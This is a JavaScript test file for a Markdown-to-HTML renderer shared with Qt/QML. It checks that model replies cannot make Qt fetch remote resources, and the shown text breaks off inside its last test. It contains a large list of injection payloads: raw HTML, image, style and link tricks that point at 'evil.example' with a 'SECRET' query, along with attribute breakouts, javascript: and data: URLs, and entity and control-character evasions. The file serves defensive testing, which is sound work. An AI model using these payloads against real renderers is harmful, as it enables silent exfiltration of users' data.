import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { blockMarkdown } from "./media.js";

// TextFormat.js is shared with QML, so it is CommonJS-compatible like
// TourModel.js, not an ES module.
const require = createRequire(import.meta.url);
const T = require("../TextFormat.js");

const ROOT = "/home/u/.local/share/nixi/images";
const PICTURE = `![image](file://${ROOT}/0123456789abcdef.png)`;
const rich = (text, root = ROOT) => T.richText(text, root);

// --- the vulnerability this file exists for (#42, #279) -------------------
// Qt's Markdown and HTML importers load remote images, style sheets and
// backgrounds on render. Measured on Qt 6.12.1: 54 of 126 payloads were fetched
// through the filter this renderer replaces, by raw HTML, by fences the filter
// read differently from md4c, by front matter and by md4c's 32-backtick limit.
// So the output is checked against everything Qt could read as markup, not
// against a list of known payloads.

// Every piece richText may write. Anything else in its output is a hole.
const entity = "&(?:amp|lt|gt|quot);";
const PIECE = new RegExp([
  `<p><img src="file://${ROOT}/(?:[0-9a-f]{16}\\.(?:png|jpg|webp|gif)|chart-[0-9a-f]{16}\\.svg)"/></p>`,
  '[^<>&"]', entity, '<code style="white-space:pre-wrap">',
  "</?(?:p|i|b|s|code|pre|h[1-6]|ul|ol|li|blockquote|tr|th|td)>", "<(?:br|hr)/>", "</(?:a|table)>",
  '<ol start="\\d{1,9}">', '<t[hd] align="(?:left|center|right)">',
  '<table border="1" cellspacing="0" cellpadding="4" style="border-collapse:collapse">',
  `<a href="(?:[^<>&"]|${entity})*">`,   // any target: Qt does not load an href, and a click goes through openableLink
].join("|"), "iy");

function onlyOwnMarkup(html, source) {
  for (let at = 0; at < html.length;) {
    PIECE.lastIndex = at;
    const piece = PIECE.exec(html);
    assert.ok(piece, `markup richText did not write, at ${JSON.stringify(html.slice(at, at + 80))} for ${JSON.stringify(String(source).slice(0, 200))}`);
    at = PIECE.lastIndex;
  }
  assert.ok(!/<a [^<]*(?:<(?!\/a>)[^<]*)*<a /.test(html), `a link inside a link for ${JSON.stringify(String(source).slice(0, 200))}`);
}

const CODE = '<code style="white-space:pre-wrap">';
const TABLE = '<table border="1" cellspacing="0" cellpadding="4" style="border-collapse:collapse">';
const U = "http://evil.example/p?d=SECRET";
const IMG = `<img src="${U}"/>`;
const PAYLOADS = [
  // raw HTML, which no earlier filter looked at
  IMG, `text ${IMG} text`, `<img src="${U}"></img>`, `<a href="http://x.invalid">${IMG}</a>`,
  `<div style="background-image:url(${U})">x</div>`, `<style>p{background-image:url(${U})}</style><p>x</p>`,
  `<link rel="stylesheet" href="${U}"/>\n\nx`, `<body background="${U}">x</body>`, `<table background="${U}"><tr><td>x</td></tr></table>`,
  `<ul style="list-style-image:url(${U})"><li>x</li></ul>`, `<svg><image href="${U}"/></svg>`, `<!-- x -->${IMG}`,
  `# t ${IMG}`, `- item ${IMG}`, `> q ${IMG}`, `| a | b |\n|---|---|\n| ${IMG} | c |`, `x[^1]\n\n[^1]: y ${IMG}`,
  '<img src="http&#58;//evil.example&#58;80/p"/>', `&lt;img src="${U}"&gt; &#60;img src="${U}"&#62; &amp;lt;img&amp;gt;`,
  // every image form
  `![a](${U})`, `![a][r]\n\n[r]: ${U}`, `![leak]\n\n[leak]: ${U}`, `![a][]\n\n[a]: ${U}`, `![a ![b](${ROOT}/a.png)](${U})`,
  `![a\\](${ROOT}/a.png)](${U})`, `![see [this] shot](${U})`, `![a\\]b](${U})`, `![x](${U}`, `!\u2060[a](${U})`, `&#33;[a](${U})`, `[![x](${U})](http://x.invalid)`,
  // code the earlier filters and md4c disagreed about
  "```a`b\n" + IMG, "```\n~~~\n```\n" + IMG, "````\nc\n```\nc\n````\n" + IMG, "\t```\n\n" + IMG, "\u00a0```\n\n" + IMG,
  "a ` b\n`" + IMG + "`", "\\`" + IMG + "`", "\\\\`" + IMG + "` tail `x`", "```a\r" + IMG + "\r```\r" + IMG,
  "- ~~~\n  ```\n" + IMG + "\n```", "> ~~~\n```\n" + IMG + "\n```\n" + IMG, "`a\n\n" + IMG + "\n\nb`", "<!--\n\n```\n-->" + IMG + "\n```",
  // what passed the escape-and-rebuild prototype: front matter and the backtick limit
  "---\n```\n---\n" + IMG + "\n```", "---\n\nHere is the file:\n\n```yaml\nname: x\n---\n" + IMG + "\n```\n\ndone",
  "---\r\n```\r\n---\r\n" + IMG + "\r\n```", "`a" + "`".repeat(32) + " " + IMG + " `",
  // aimed at this renderer: attributes, entities, control characters, the picture line
  `[x](http://e.invalid/"><img src="${U}">)`, `[x](<http://e.invalid/"><img src="${U}">>)`, `[x](http://e.invalid/'><img src='${U}'>)`,
  `[x](http://e.invalid/&quot;&gt;&lt;img src=&quot;${U}&quot;&gt;)`, `<http://e.invalid/"onx="><img src="${U}">`,
  `http://e.invalid/"><img src="${U}">`, `[x](http://e.invalid "t"><img src="${U}">")`, `[<img src="${U}"/>](http://e.invalid)`,
  `<\u0000img src="${U}"/> <i\u0000mg src="${U}"/> &\u0000lt;`, `<\u001bimg src="${U}"/>`, `\ufffc ${IMG} \ufffc`,
  `![a" src="${U}" x="](file://${ROOT}/0123456789abcdef.png)`, `![image](file://${ROOT}/0123456789abcdef.png"><img src="${U}">)`,
  `![image](file://evil.example${ROOT}/0123456789abcdef.png)`, `![image](file://${ROOT}/0123456789abcdef.png?u=${U})`,
  `1"><img src="${U}">. x`, `| a |\n|:-"><img src="${U}">-:|\n| b |`, "```\"><img src=\"" + U + "\">\ncode\n```",
  "```\n</pre>" + IMG + "<pre>\n```", "`</code>" + IMG + "<code>`", ">".repeat(40) + " " + IMG, `*a [b*](http://e.invalid) ${IMG} **c _d** e_`,
  "\\```" + IMG + "``",
  // links of any scheme, links in links, and the two tags that are kept
  `[x](javascript:"><img src="${U}">)`, `[x](file:///a"onx="${U})`, `[x](data:text/html,${IMG})`, `[[a](${U})](${U}) [${U}](${U})`,
  `<kbd>${IMG}</kbd>`, `<kbd src="${U}">x</kbd>`, `<br src="${U}">`, `<kbd><br/></kbd><kbd>`, `<br\u0000><k\u0000bd>${IMG}</kbd >`,
];

test("a reply is written only in markup the renderer chose (#279)", () => {
  for (const payload of PAYLOADS) {
    const html = rich(payload);
    onlyOwnMarkup(html, payload);
    assert.ok(!/<img(?! src="file:\/\/\/home\/u\/\.local\/share\/nixi\/images\/(?:[0-9a-f]{16}\.(?:png|jpg|webp|gif)|chart-[0-9a-f]{16}\.svg)")/.test(html), payload);
  }
});

test("no mix of Markdown and HTML pieces gets markup through (#279)", () => {
  const bits = ["<", ">", "&", '"', "'", "`", "``", "```", "~~~", "*", "**", "_", "~~", "[", "]", "(", ")", "!", "\\", "|", "-", "#", "> ",
    "\n", "\n\n", "\t", " ", "  ", "    ", "1. ", "- ", "---", "|-|-|", "x", "img src=", "http://e.invalid/", "https://e.invalid", "file://" + ROOT + "/",
    "0123456789abcdef.png", PICTURE, IMG, "&lt;", "&#60;", "&#x26;", "&#34;", "&", "#60;", "lt;", "style=", "url(", "<a href=", "</pre>", "</code>", "\r", "\u0000", "\u2028", "é", "a b",
    "<kbd>", "</kbd>", "<br>", "<br/>", "](", "](http://e.invalid)", "](file:///x)", '"t")'];
  let seed = 279;
  const next = (n) => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) % n;
  for (let round = 0; round < 4000; round++) {
    let text = "";
    for (let k = 2 + next(40); k > 0; k--) text += bits[next(bits.length)];
    onlyOwnMarkup(rich(text), text);
  }
});

test("only the bridge's own picture line draws a picture (#42, #279)", () => {
  assert.equal(rich(PICTURE), `<p><img src="file://${ROOT}/0123456789abcdef.png"/></p>`);
  assert.match(rich(`A chart:\n![CPU (last hour)](file://${ROOT}/chart-00aa00aa00aa00aa.svg)\ndone`), /<p>A chart:<\/p><p><img src="[^"]*chart-00aa00aa00aa00aa\.svg"\/><\/p><p>done<\/p>/);
  for (const no of [
    `see ${PICTURE} here`,                                  // not a line of its own
    `![old svg](file://${ROOT}/00aa00aa00aa00aa.svg)`,      // old SVG name form from before #279
    `![image](file://${ROOT}/../images/0123456789abcdef.png)`,
    `![image](file://${ROOT}/%2e%2e/images/0123456789abcdef.png)`,
    `![image](file://${ROOT}/sub/0123456789abcdef.png)`,
    `![image](file://${ROOT}-evil/0123456789abcdef.png)`,
    `![image](file://${ROOT}/notes.png)`,                   // not a name the bridge gives
    `![image](file://${ROOT}/0123456789abcdef.html)`,
    `![image](${ROOT}/0123456789abcdef.png)`, "![image](file:///etc/shadow.png)", `![image](${U})`,
    "![d](data:image/png;base64,AAAA)", "![p](//evil.example/h.png)", "![x](javascript:alert(1))",
  ]) assert.ok(!rich(no).includes("<img"), no);
  // No root, no picture.
  assert.ok(!T.richText(PICTURE).includes("<img"));
  assert.ok(!T.richText(PICTURE, "").includes("<img"));
  assert.ok(!T.richText("![image](file:///0123456789abcdef.png)", "").includes("<img"));
});

test("the line the bridge writes is the line the card draws (#86, #279)", (t) => {
  const dir = mkdtempSync(join(tmpdir(), "nixi pictures-"));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const data = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";
  const { markdown, error } = blockMarkdown({ type: "image", mimeType: "image/png", data }, dir);
  assert.ok(markdown, error);
  assert.match(rich("Here:" + markdown + "done", dir), /^<p>Here:<\/p><p><img src="file:[^"]*\/[0-9a-f]{16}\.png"\/><\/p><p>done<\/p>$/);
});

test("a refused picture and raw HTML are shown as written (#279)", () => {
  assert.equal(rich("![d](data:image/png;base64,AAAA)"), "<p>![d](data:image/png;base64,AAAA)</p>");
  assert.equal(rich("use <b>bold</b> &amp; `Vec<String>`"), `<p>use &lt;b&gt;bold&lt;/b&gt; &amp; ${CODE}Vec&lt;String&gt;</code></p>`);
});

test("the key and line-break tags replies use are kept, and only those", () => {
  assert.equal(rich("Press <kbd>Super</kbd>+<KBD>Enter</KBD><br>then<br/>a<br />b"), "<p>Press <code>Super</code>+<code>Enter</code><br/>then<br/>a<br/>b</p>");
  assert.equal(rich("| a<br>b |\n|---|\n| <kbd>W</kbd> |"), TABLE + "<tr><th>a<br/>b</th></tr><tr><td><code>W</code></td></tr></table>");
  assert.equal(rich("</kbd> alone, <kbd class=x>, `<br>`, <kbd>open"), `<p>&lt;/kbd&gt; alone, &lt;kbd class=x&gt;, ${CODE}&lt;br&gt;</code>, &lt;kbd&gt;open</p>`);
});

test("links: one per label, and only http and https may be opened (#42)", () => {
  assert.equal(rich("[docs](https://nix.dev/a_(b)?x=1&y=2)"), '<p><a href="https://nix.dev/a_(b)?x=1&amp;y=2">docs</a></p>');
  assert.equal(rich("see https://nix.dev/x. and <http://a.example>"), '<p>see <a href="https://nix.dev/x">https://nix.dev/x</a>. and <a href="http://a.example">http://a.example</a></p>');
  // A label that is an address is one link to the target, not a second link that swallows it.
  // An address with Markdown escapes or character references opens what it stands for, as before our own renderer.
  for (const [typed, href] of [["https://e.org/F_\\(m\\)", "https://e.org/F_(m)"], ["https://e.org/a\\)b", "https://e.org/a)b"],
    ["https://e.org/?a=1&amp;b=2", "https://e.org/?a=1&amp;b=2"], ["https://e.org/?q=&quot;&#60;", "https://e.org/?q=&quot;&lt;"],
    ["https://e.org/\\&amp;", "https://e.org/&amp;amp;"], ["https://e.org/a\\b", "https://e.org/a\\b"], ["https://e.org/&#10;x", "https://e.org/&amp;#10;x"]])
    assert.equal(rich(`[x](${typed})`), `<p><a href="${href}">x</a></p>`, typed);
  assert.equal(rich("[https://nix.dev](https://nix.dev)"), '<p><a href="https://nix.dev">https://nix.dev</a></p>');
  assert.equal(rich("See [the manual at https://nix.dev/manual](https://nix.dev/manual/nix)."), '<p>See <a href="https://nix.dev/manual/nix">the manual at https://nix.dev/manual</a>.</p>');
  assert.equal(rich("[a [b](http://b.example) <http://c.example>](http://a.example)"), '<p><a href="http://a.example">a b http://c.example</a></p>');
  assert.equal(rich("(see https://en.wikipedia.org/wiki/Nix_(package_manager))."), '<p>(see <a href="https://en.wikipedia.org/wiki/Nix_(package_manager)">https://en.wikipedia.org/wiki/Nix_(package_manager)</a>).</p>');
  // The bridge's own resource line (media.js link()) is a file:// link. It is drawn as a link, as
  // before, and the click is what is refused.
  assert.equal(rich("\n[flake.nix](file:///home/u/my%20flake.nix)\n"), '<p><a href="file:///home/u/my%20flake.nix">flake.nix</a></p>');
  for (const no of ["file:///etc/passwd", "javascript:alert(1)", "ftp://a", "mailto:a@b", "//a.example", "data:text/html,x"])
    assert.ok(!rich(`${no} <${no}>`).includes("<a"), no);
  for (const ok of ["http://a.example", "https://a.example/x?y=1", "HTTPS://A"])
    assert.ok(T.openableLink(ok), ok);
  for (const no of ["file:///etc/passwd", "javascript:alert(1)", "ftp://a", "", "mailto:a@b", "//a.example", "data:text/html,x"])
    assert.ok(!T.openableLink(no), no);
});

test("closing quotes, an ellipsis and Chinese punctuation are not part of a bare address (#279)", () => {
  const link = (url) => `<a href="${url}">${url}</a>`;
  const [a, b] = ["https://a.example/b", "https://de.example/K\u00e4se/x"].map(link);
  assert.equal(rich("\u201chttps://a.example/b\u201d (\u2018https://a.example/b\u2019) \u00abhttps://a.example/b\u00bb https://a.example/b\u2026 https://de.example/K\u00e4se/x"),
    `<p>\u201c${a}\u201d (\u2018${a}\u2019) \u00ab${a}\u00bb ${a}\u2026 ${b}</p>`);
  assert.equal(rich("https://a.example/b\uff0c\u4e2d\u6587\uff08https://a.example/b\uff09\u3002"), `<p>${a}\uff0c\u4e2d\u6587\uff08${a}\uff09\u3002</p>`);
});

test("a link target over the cap is text, never a link to a shortened address (#279)", () => {
  const long = "https://a.example/?t=" + "x".repeat(2048 - 21);
  assert.equal(long.length, 2048);
  for (const text of [long, `<${long}>`, `[a](${long})`]) assert.ok(rich(text).includes(`<a href="${long}">`), text.slice(0, 5));
  assert.equal(rich(`see ${long}&lt;END, ok`), `<p>see ${long}&amp;lt;END, ok</p>`);
  assert.equal(rich(`<${long}y>`), `<p>&lt;${long}y&gt;</p>`);
  assert.equal(rich(`[a](${long}y)`), `<p>[a](${long}y)</p>`);
});

test("failed link targets share one budget (#279)", () => {
  // Without it "[](" repeated takes 40 times as long. What it costs: a link after that many failures stays text.
  assert.ok(!rich("[" + "](((((".repeat(600) + " [late](http://a.example)").includes(">late</a>"));
  assert.ok(rich("[" + "](((((".repeat(2) + " " + "x ".repeat(100) + "[late](http://a.example)").includes(">late</a>"));
});

test("control characters and Qt's object character are dropped (#279)", () => {
  for (let code = 0; code <= 0xa0; code++) {
    const kept = code === 9 || code === 10 || code === 13 || (code >= 0x20 && code < 0x7f) || code === 0xa0;
    if (!kept) assert.equal(rich(`a${String.fromCharCode(code)}b`), "<p>ab</p>", code.toString(16));
  }
  assert.equal(rich("a\ufffcb"), "<p>ab</p>");
  assert.equal(rich("a\u00a0b\tc\rd"), "<p>a\u00a0b\tc\nd</p>");
});

// Entities stand for text: read once, after the structure is found, and never in code.
test("entities are shown as their characters, and never make markup (#279)", () => {
  assert.equal(rich("a &lt; b &amp;&amp; c &rarr; d &copy;"), "<p>a &lt; b &amp;&amp; c \u2192 d \u00a9</p>");
  assert.equal(rich("# A&nbsp;&#x2014;&#8212;\n\n| &#124; |\n|---|\n| &#x1F600; |"), "<h1>A\u00a0\u2014\u2014</h1>" + TABLE + "<tr><th>|</th></tr><tr><td>\u{1f600}</td></tr></table>");
  assert.equal(rich('&lt;img src="x"&gt; &#60;b&#62; &#x3c;br&#x3e;'), "<p>&lt;img src=&quot;x&quot;&gt; &lt;b&gt; &lt;br&gt;</p>");
  // Once only, and not as Markdown.
  assert.equal(rich("&amp;lt; &#38;lt; &#42;a&#42; &#91;a](http://a.example)"), '<p>&amp;lt; &amp;lt; *a* [a](<a href="http://a.example">http://a.example</a>)</p>');
  // Typed: in code, behind a backslash, and what is no entity. In a link target it is read, and stays inside the attribute.
  assert.equal(rich("`&lt;`\n\n```\n&lt;\n```"), `<p>${CODE}&amp;lt;</code></p><pre>&amp;lt;</pre>`);
  assert.equal(rich("\\&lt; &\\#60; &lt\\;"), "<p>&amp;lt; &amp;#60; &amp;lt;</p>");
  assert.equal(rich("[a](http://a.example/?x&lt;y)"), '<p><a href="http://a.example/?x&lt;y">a</a></p>');
  assert.equal(rich("[a](http://a.example/&quot;&gt;&lt;img)"), '<p><a href="http://a.example/&quot;&gt;&lt;img">a</a></p>');
  for (const no of ["&nosuch;", "&constructor;", "&toString;", "&lt", "&;", "&#;", "&#x;", "&#0;", "&#9;", "&#10;", "&#x1b;", "&#127;", "&#x9f;",
    "&#xD800;", "&#xdfff;", "&#xFFFC;", "&#65532;", "&#x110000;", "&#9999999;"])
    assert.equal(rich(no), `<p>${no.replace("&", "&amp;")}</p>`, no);
});

// --- what replies keep (#279 O3) -------------------------------------------

test("headings, emphasis, inline code, rules and quotes", () => {
  assert.equal(rich("# One\n\n### Three ###\n\n#hashtag"), "<h1>One</h1><h3>Three</h3><p>#hashtag</p>");
  assert.equal(rich("**bold** *it* _it_ __bold__ ***both*** ~~gone~~"), "<p><b>bold</b> <i>it</i> <i>it</i> <b>bold</b> <b><i>both</i></b> <s>gone</s></p>");
  assert.equal(rich("snake_case_name, 2 * 3 * 4, \\*literal\\*, a ~ b"), "<p>snake_case_name, 2 * 3 * 4, *literal*, a ~ b</p>");
  assert.equal(rich("run `nix  flake check` and ``a ` b``"), `<p>run ${CODE}nix  flake check</code> and ${CODE}a \` b</code></p>`);
  assert.equal(rich("above\n\n---\n\n> quoted **text**\n> more"), "<p>above</p><hr/><blockquote><p>quoted <b>text</b>\nmore</p></blockquote>");
  assert.equal(rich("one  \ntwo\\\nthree\nfour"), "<p>one<br/>two<br/>three\nfour</p>");
});

test("stars and underscores that are no emphasis stay (#279)", () => {
  for (const typed of ["call f(**kwargs) then g(**kw) now", "copy a/*x to b/*y", "int (*fn)(void) and (*g)(x)", "f(*args, **kw) and g(*args, **kw)", "all of src/**/*.c", "(_a and (_b"])
    assert.equal(rich(typed), `<p>${typed}</p>`);
  assert.equal(rich("(**a**) \"*b*\" **\"c\"**, **Note:** _(d)_ \u201c**e.**\u201d **2*3** a*b*c **`f`**"),
    `<p>(<b>a</b>) &quot;<i>b</i>&quot; <b>&quot;c&quot;</b>, <b>Note:</b> <i>(d)</i> \u201c<b>e.</b>\u201d <b>2*3</b> a<i>b</i>c <b>${CODE}f</code></b></p>`);
  assert.equal(rich("*a **b***, **c *d***"), "<p><i>a <b>b</b></i>, <b>c <i>d</i></b></p>");
});

test("code blocks are kept byte for byte", () => {
  const code = "{ pkgs ? import <nixpkgs> {} }:\n\n\n  ![x](http://evil.example/p)  # two  spaces\n\t**tab**";
  assert.equal(rich("before\n\n```nix\n" + code + "\n```\nafter"),
    "<p>before</p><pre>" + code.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;") + "</pre><p>after</p>");
  assert.equal(rich("~~~\n```\n~~~"), "<pre>```</pre>");
  assert.equal(rich("````\n```\nx\n````"), "<pre>```\nx</pre>");
});

test("lists nest, keep their numbers and hold code blocks", () => {
  assert.equal(rich("1. one\n   ```sh\n   cat <f\n   ```\n2. two\n   - a\n     - b\n3. three"),
    "<ol><li>one<pre>cat &lt;f</pre></li><li>two<ul><li>a<ul><li>b</li></ul></li></ul></li><li>three</li></ol>");
  assert.equal(rich("intro\n\n5. five\n6. six"), '<p>intro</p><ol start="5"><li>five</li><li>six</li></ol>');
  assert.equal(rich("- a\n\n- b\n\n  more"), "<ul><li><p>a</p></li><li><p>b</p><p>more</p></li></ul>");
  assert.equal(rich("text\n- a\n* b\n\nafter"), "<p>text</p><ul><li>a</li><li>b</li></ul><p>after</p>");
  // Inside a paragraph a year or a dash is text, and a line that only looks like a table keeps its space.
  assert.equal(rich("It was\n2019.\n-\nthen"), "<p>It was\n2019.\n-\nthen</p>");
  assert.equal(rich("- a\n  b|c|d\n  e"), "<ul><li>a\nb|c|d\ne</li></ul>");
});

test("tabs indent lists and the code in them, and stay in code (#279)", () => {
  assert.equal(rich("- a\n\t- b\n\t- c\n- d"), "<ul><li>a<ul><li>b</li><li>c</li></ul></li><li>d</li></ul>");
  assert.equal(rich("- a\n\t1. b\n\t\t- c\n-\td"), "<ul><li>a<ol><li>b<ul><li>c</li></ul></li></ol></li><li>d</li></ul>");
  assert.equal(rich("1. a\n\n\t```sh\n\tcmd1\n\tcmd2\n\t```\n2. b"), "<ol><li><p>a</p><pre>cmd1\ncmd2</pre></li><li><p>b</p></li></ol>");
  // Only the indentation of the fence goes: a Makefile keeps its tabs.
  assert.equal(rich("- a\n\t1. b\n\t\t```make\n\t\tall:\n\t\t\tgcc\n\t\t```\n- c"), "<ul><li>a<ol><li>b<pre>all:\n\tgcc</pre></li></ol></li><li>c</li></ul>");
  assert.equal(rich("1. a\n   ```\n   all:\n   \tgcc\n   ```\n2.\tb"), "<ol><li>a<pre>all:\n\tgcc</pre></li><li>b</li></ol>");
  assert.equal(rich("> - a\n> \t- b\n>\n> ```\n> \tx\n> ```"), "<blockquote><ul><li>a<ul><li>b</li></ul></li></ul><pre>\tx</pre></blockquote>");
  // After code that was left open, too.
  assert.equal(rich("- a\n\t```\n\tx\nb\n\n- c\n\t- d"), "<ul><li>a<pre>x</pre></li></ul><p>b</p><ul><li>c<ul><li>d</li></ul></li></ul>");
});

test("a wrapped line indented less than its item stays in the item (#279)", () => {
  assert.equal(rich("9. Nine\n detail\n10. Ten\n   more\n11. Eleven\n12. Twelve"),
    '<ol start="9"><li>Nine\ndetail</li><li>Ten\nmore</li><li>Eleven</li><li>Twelve</li></ol>');
  assert.equal(rich("1. Open the menu\nand pick Install\n2. Search\n3. Apply"),
    "<ol><li>Open the menu\nand pick Install</li><li>Search</li><li>Apply</li></ol>");
  assert.equal(rich("- a\n  - b\nwrapped\n- c"), "<ul><li>a<ul><li>b\nwrapped</li></ul></li><li>c</li></ul>");
  // Only paragraph text goes on: not after a blank line or a code block, and not when a block begins.
  assert.equal(rich("- a\n\nafter"), "<ul><li>a</li></ul><p>after</p>");
  assert.equal(rich("- a\n  ```\n  x\n  ```\nafter"), "<ul><li>a<pre>x</pre></li></ul><p>after</p>");
  assert.equal(rich("- a\n  ```\n  x\nafter"), "<ul><li>a<pre>x</pre></li></ul><p>after</p>");
  assert.equal(rich("- a\n  - ```\n    x\n  b\nwrapped"), "<ul><li>a<ul><li><pre>x</pre></li></ul>b\nwrapped</li></ul>");
  assert.equal(rich("- a\n# H\n- b\n---\n- c\n> q"), "<ul><li>a</li></ul><h1>H</h1><ul><li>b</li></ul><hr/><ul><li>c</li></ul><blockquote><p>q</p></blockquote>");
  assert.equal(rich("- a\n" + PICTURE), `<ul><li>a</li></ul><p><img src="file://${ROOT}/0123456789abcdef.png"/></p>`);
});

test("tables, with alignment and escaped pipes", () => {
  assert.equal(rich("| Key | Action | n |\n|:--|:-:|--:|\n| `Super + W` | **Close** | 2 |\n| a \\| b |"),
    '<table border="1" cellspacing="0" cellpadding="4" style="border-collapse:collapse">'
    + '<tr><th align="left">Key</th><th align="center">Action</th><th align="right">n</th></tr>'
    + '<tr><td align="left">' + CODE + 'Super + W</code></td><td align="center"><b>Close</b></td><td align="right">2</td></tr>'
    + '<tr><td align="left">a | b</td><td align="center"></td><td align="right"></td></tr></table>');
  // A | in a code span stays in its cell; a mark that opens no span splits nothing off.
  assert.equal(rich("| cmd | what |\n|---|---|\n| `ps | grep x` | finds x |\n| ``x `|| y`` | runs `y |\n| \\` | ` |"),
    TABLE + "<tr><th>cmd</th><th>what</th></tr>" + `<tr><td>${CODE}ps | grep x</code></td><td>finds x</td></tr>`
    + `<tr><td>${CODE}x \`|| y</code></td><td>runs \`y</td></tr><tr><td>\`</td><td>\`</td></tr></table>`);
  assert.equal(rich("| `a|b` | c |\n|---|---|\n| x | y |"),
    TABLE + `<tr><th>${CODE}a|b</code></th><th>c</th></tr><tr><td>x</td><td>y</td></tr></table>`);
  assert.equal(rich("a | b\nnot a table"), "<p>a | b\nnot a table</p>");
});

test("a reply still arriving shows what it has", () => {
  // Each prefix of a reply is rendered while it streams.
  const reply = "# Title\n\nSome **bold `code` and a [link](https://nix.dev)\n\n1. one\n   ```sh\n   echo <hi>\n   ```\n\n| a | b |\n|---|---|\n| 1 | 2 |\n";
  for (let n = 0; n <= reply.length; n++) onlyOwnMarkup(rich(reply.slice(0, n)), reply.slice(0, n));
  assert.equal(rich("an **unclosed bold and `tick"), "<p>an **unclosed bold and `tick</p>");
  assert.equal(rich("```sh\necho <hi>"), "<pre>echo &lt;hi&gt;</pre>");
  assert.equal(rich(""), "");
  assert.equal(rich(null), "");
});

// --- very long or hostile replies -------------------------------------------

test("time and output grow with the reply, not with its square", () => {
  const fill = (s, n) => s.repeat(Math.ceil(n / s.length)).slice(0, n);
  const shapes = {
    "open emphasis": (n) => fill("*a ", n), "open strong": (n) => fill("**a __b ", n), "close only": (n) => fill("a* b_ ", n),
    "brackets": (n) => fill("[", n), "brackets then stars": (n) => fill("[", n / 2) + fill("a* ", n / 2),
    "link never closed": (n) => fill("[a](http://a", n), "link never opened": (n) => fill("](aaaa", n), "title never closed": (n) => "[" + fill('](http://a "', n),
    "angle links": (n) => fill("<http://a ", n), "one long address": (n) => "http://" + fill("a", n), "addresses": (n) => fill("http://a.b/c ", n),
    "tick runs of every length": (n) => { let s = ""; for (let k = 1; s.length < n; k++) s += "`".repeat(k) + "a"; return s; },
    "ticks": (n) => fill("`", n), "code spans": (n) => fill("`a` ", n), "backslashes": (n) => fill("\\", n),
    "spaces": (n) => "a" + fill(" ", n) + "b\nc", "heading spaces": (n) => "# " + fill(" ", n) + "x #", "rule-like": (n) => fill("- ", n) + "x",
    "deep quote": (n) => fill(">", n) + " x", "deep quote lines": (n) => fill(">>>>>>>>>>>> x\n", n),
    "deep list": (n) => { let s = ""; for (let k = 0; s.length < n; k++) s += " ".repeat(Math.min(k, 200) * 2) + "- x\n"; return s; },
    "nested emphasis": (n) => fill("*_", n / 2) + "x" + fill("_*", n / 2), "pipes": (n) => fill("|", n) + "\n" + fill("|-", n) + "\n" + fill("|", n),
    "wide table, short rows": (n) => fill("a|", n / 3) + "\n" + fill("-|", n / 3) + "\n" + fill("x|\n", n / 3), "long table": (n) => "a|b\n-|-\n" + fill("x|y\n", n),
    "picture-like": (n) => "![a](file://" + fill("/", n) + ")", "fences": (n) => fill("```\n~~~\n", n), "blank lines in an item": (n) => "- a\n" + fill("\n", n) + "  b",
    "items and blanks": (n) => fill("- a\n\n\n\n", n), "one-letter lines": (n) => fill("a\r\n", n), "trailing spaces": (n) => fill("a   \n", n),
    "html": (n) => fill('<img src="http://x/a"/>&lt;&amp;', n),
    // Found by the review: each "](" read up to LIMIT characters again, 2.5 s for 6 kB in the QML engine.
    "one bracket, many link ends": (n) => "[" + fill("](", n), "link ends with brackets": (n) => "[" + fill("](((((((((", n),
    "brackets, many link ends": (n) => fill("[", n / 2) + fill("](", n / 2), "link ends with titles": (n) => fill("[", n / 4) + fill('](a "', n),
    "links in links": (n) => fill("[", n / 12) + "x" + fill("](http://a)", n), "addresses in a label": (n) => "[" + fill("http://a ", n) + "](http://b)",
    "entities": (n) => fill("&lt;&#60;&", n), "ampersands": (n) => fill("&", n), "escapes": (n) => fill("\\&", n), "wrapped items": (n) => fill("- a\nb\n", n),
    "one wrapped item": (n) => "- a\n" + fill("b\n", n), "deep wrapped item": (n) => "- ".repeat(9) + "a\n" + fill("b\n", n), "markers in an item": (n) => "- a\n  " + fill("> ", n) + "\nb",
    "tabs": (n) => "- a\n" + fill("\t", n) + "b", "tab lines": (n) => fill("- a\n\t- b\n\t\tc\n", n), "tabs in code": (n) => "- ```\n" + fill("\t\tx\n", n), "quotes and a tab": (n) => fill("> ", n) + "\tx",
    "stars of every kind": (n) => fill("(*a ***b** c*d **e", n), "stars kept apart": (n) => fill("a**b ", n / 2) + fill("c*d ", n / 2),
    "rows of code spans": (n) => "a|b\n-|-\n" + fill("`x|y`|z\n", n), "tick runs in a row": (n) => { let s = "a|b\n-|-\n|"; for (let k = 1; s.length < n; k++) s += "`".repeat(k) + "a"; return s; },
    "addresses and commas": (n) => fill("http://a\uff0c", n),
    "keys": (n) => fill("<kbd>", n), "keys closed": (n) => fill("<kbd>a</kbd><br>", n), "bracketed addresses": (n) => fill("http://a))))))))) ", n),
  };
  for (const [name, make] of Object.entries(shapes)) {
    const run = (n) => { const text = make(n); const began = process.hrtime.bigint(); const html = rich(text); return { ms: Number(process.hrtime.bigint() - began) / 1e6, html, text }; };
    run(20000);
    const small = run(50000), big = run(500000);
    // Linear is x10. Quadratic is x100, and two of these took 12 s and 92 s for 1 MB before they were fixed.
    assert.ok(big.ms < Math.max(1500, small.ms * 40), `${name}: ${small.ms.toFixed(0)} ms for 50 kB, ${big.ms.toFixed(0)} ms for 500 kB`);
    assert.ok(big.html.length < big.text.length * 12, `${name}: output ${big.html.length} for input ${big.text.length}`);
  }
});

test("a bare address in Chinese or Japanese text ends at the bracket or quote around it", () => {
  const a = '<a href="https://a.example/b">https://a.example/b</a>';
  for (const [open, close] of ["()", "\u201c\u201d", "\u3008\u3009", "\u300a\u300b", "\u300c\u300d", "\u300e\u300f", "\u3010\u3011", "\u3014\u3015"])
    assert.equal(rich(`${open}https://a.example/b${close}\u3068 x`), `<p>${open}${a}${close}\u3068 x</p>`);
  assert.equal(rich("(https://a.example/b_(c)d)\u3068"), '<p>(<a href="https://a.example/b_(c)d">https://a.example/b_(c)d</a>)\u3068</p>');
});

test("indented code is shown as typed: its lines, its spaces and its marks", () => {
  assert.equal(rich("Run:\n\n    x = *a*\n\n      def __init__(self): # <b>\n\nThen *done*."),
